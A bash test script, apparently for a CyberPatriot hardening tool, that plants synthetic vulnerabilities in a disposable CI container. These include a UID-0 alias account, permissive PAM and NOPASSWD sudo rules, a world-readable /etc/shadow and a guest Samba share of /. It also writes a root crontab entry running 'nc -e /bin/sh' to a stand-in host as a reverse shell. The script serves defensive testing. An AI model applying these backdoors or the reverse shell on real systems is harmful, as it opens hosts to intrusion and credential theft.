#!/usr/bin/env bash
# =============================================================================
#  tests/plant-vulns.sh — Plants synthetic CyberPatriot vulnerabilities inside
#  a DISPOSABLE CI container (Ubuntu 22.04 / 24.04 / Debian 12) for integration
#  testing of ccp-script.sh. DO NOT run on a real host!
# =============================================================================
set -euo pipefail

if [[ ! -f /.dockerenv && "${CCP_ALLOW_PLANT:-0}" != "1" ]]; then
  echo "Refusing to run outside a container (set CCP_ALLOW_PLANT=1 to override)." >&2
  exit 1
fi

echo "=== Planting synthetic vulnerabilities ==="

# 1. Users & groups
useradd -m -s /bin/bash alice
useradd -m -s /bin/bash bob
useradd -m -s /bin/bash badguy
echo "alice:TestStrong!2026#9" | chpasswd -c SHA512 || true
echo "bob:TestStrong!2026#9" | chpasswd -c SHA512 || true
echo "badguy:weakpass" | chpasswd -c SHA512 || true
usermod -aG sudo alice
usermod -g sudo bob
usermod -aG adm bob
# UID-0 alias
useradd -M -o -u 0 -g 0 -s /bin/bash shadowroot || true
# System account with shell
chsh -s /bin/sh sys || usermod -s /bin/sh sys || true

# 2. Password policy & PAM
mkdir -p /etc/pam.d /etc/security
cat > /etc/login.defs <<'EOF'
UID_MIN 1000
UID_MAX 60000
PASS_MAX_DAYS 99999
PASS_MIN_DAYS 0
PASS_WARN_AGE 7
UMASK 022
ENCRYPT_METHOD MD5
EOF
cat > /etc/pam.d/common-auth <<'EOF'
auth [success=1 default=ignore] pam_unix.so nullok
auth requisite pam_permit.so
EOF
cat > /etc/pam.d/common-password <<'EOF'
password [success=1 default=ignore] pam_unix.so obscure sha512
password requisite pam_deny.so
password required pam_permit.so
EOF

# 3. Sudoers (including /etc/sudoers.d/README trap)
mkdir -p /etc/sudoers.d
cat > /etc/sudoers.d/README <<'EOF'
# Sudoers drop-in README
Defaults !authenticate
EOF
cat > /etc/sudoers.d/badrule <<'EOF'
alice ALL=(ALL) NOPASSWD: ALL
EOF
cat > /etc/sudoers.d/uidrule <<EOF
#$(id -u bob) ALL=(ALL) NOPASSWD: ALL
EOF
chmod 440 /etc/sudoers.d/README /etc/sudoers.d/badrule /etc/sudoers.d/uidrule

# 4. Insecure permissions
chmod 644 /etc/shadow
mkdir -p /var/mail
touch /var/mail/root
chmod 644 /var/mail/root

# 5. OpenSSH (duplicate key + Match block)
mkdir -p /etc/ssh /etc/ssh/sshd_config.d
cat > /etc/ssh/sshd_config <<'EOF'
Port 22
PermitRootLogin yes
PubkeyAuthentication yes
PermitUserEnvironment yes
PermitRootLogin prohibit-password

Match User deploy
    X11Forwarding yes
EOF
chmod 644 /etc/ssh/sshd_config

# 6. Samba (SMB1 + guest + dangerous root share)
mkdir -p /etc/samba
cat > /etc/samba/smb.conf <<'EOF'
[global]
   workgroup = WORKGROUP
   server role = standalone server
   map to guest = bad user
   min protocol = LANMAN1
[public]
   path = /tmp
   guest ok = yes
[evilroot]
   path = /
   guest ok = yes
EOF

# 7. Apache2, PHP, Dovecot, Roundcube, PostgreSQL, Postfix
mkdir -p /etc/apache2/conf-enabled /etc/apache2/conf-available /etc/apache2/sites-available /etc/apache2/sites-enabled /etc/php/8.1/apache2 /etc/dovecot/conf.d /var/www/html/config /var/www/html/installer /etc/postgresql/14/main
cat > /etc/apache2/sites-available/000-default.conf <<'EOF'
<Directory /var/www/html>
  Options +Indexes
</Directory>
EOF
ln -sf /etc/apache2/sites-available/000-default.conf /etc/apache2/sites-enabled/000-default.conf
cat > /etc/apache2/conf-available/security.conf <<'EOF'
ServerTokens Full
ServerSignature On
TraceEnable On
EOF
ln -sf /etc/apache2/conf-available/security.conf /etc/apache2/conf-enabled/security.conf
cat > /etc/php/8.1/apache2/php.ini <<'EOF'
expose_php = On
display_errors = On
allow_url_fopen = On
allow_url_include = On
EOF
cat > /etc/dovecot/conf.d/10-ssl.conf <<'EOF'
ssl = no
EOF
cat > /etc/dovecot/conf.d/10-auth.conf <<'EOF'
#disable_plaintext_auth = yes
EOF
cat > /var/www/html/config/config.inc.php <<'EOF'
<?php
$config['db_dsnw'] = 'sqlite:////opt/roundcube/database.db?mode=0646';
$config['imap_host'] = 'localhost:143';
$config['enable_installer'] = true;
EOF
touch /var/www/html/installer/index.php
printf 'alice:Pa$$w0rd\n' > /var/www/html/info.txt
cat > /etc/postgresql/14/main/pg_hba.conf <<'EOF'
local all all trust
host all all 127.0.0.1/32 trust
EOF
cat > /etc/postgresql/14/main/postgresql.conf <<'EOF'
listen_addresses = '*'
EOF

# 8. APT Kali repo trap (legacy .list + DEB822 .sources)
printf '\ndeb http://http.kali.org/kali kali-rolling main non-free contrib\n' >> /etc/apt/sources.list
cat > /etc/apt/sources.list.d/evil-kali.sources <<'EOF'
Types: deb
URIs: http://http.kali.org/kali
Suites: kali-rolling
Components: main
EOF

# 9. Backdoors, hidden script, unowned SUID, crontab, /etc/hosts (with README-whitelisted host), media
printf '#!/bin/sh\necho evil\n' > /usr/bin/fakebackdoor
chmod 755 /usr/bin/fakebackdoor
cp /bin/true /usr/local/bin/renamedshell
chmod 4755 /usr/local/bin/renamedshell
printf 'print("enum")\n' > /home/bob/.hak.py
printf 'fake-mp3\n' > /home/bob/secret.mp3
chown bob:bob /home/bob/secret.mp3
cat > /etc/crontab <<'EOF'
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
* * * * * root fakebackdoor
* * * * * root nc -e /bin/sh 1.2.3.4 4444
EOF
chmod 644 /etc/crontab
cat > /etc/hosts <<'EOF'
127.0.0.1 localhost
127.0.0.1 mail.inside.out
1.2.3.4 evil.example
EOF
mkdir -p /opt/aeacus/assets
printf '<html><body><a href="http://mail.inside.out">mail</a></body></html>\n' > /opt/aeacus/assets/ReadMe.html

# 10. LightDM & Firefox prefs.js
mkdir -p /etc/lightdm /etc/firefox /home/bob/.mozilla/firefox/test.default-esr
cat > /etc/lightdm/lightdm.conf <<'EOF'
[Seat:*]
allow-guest=true
xserver-allow-tcp = True
EOF
cat > /home/bob/.mozilla/firefox/test.default-esr/prefs.js <<'EOF'
user_pref("dom.disable_open_during_load", false);
user_pref("security.OCSP.enabled", 0);
EOF
chown -R bob:bob /home/bob/.mozilla

echo "=== Vulnerabilities planted ==="
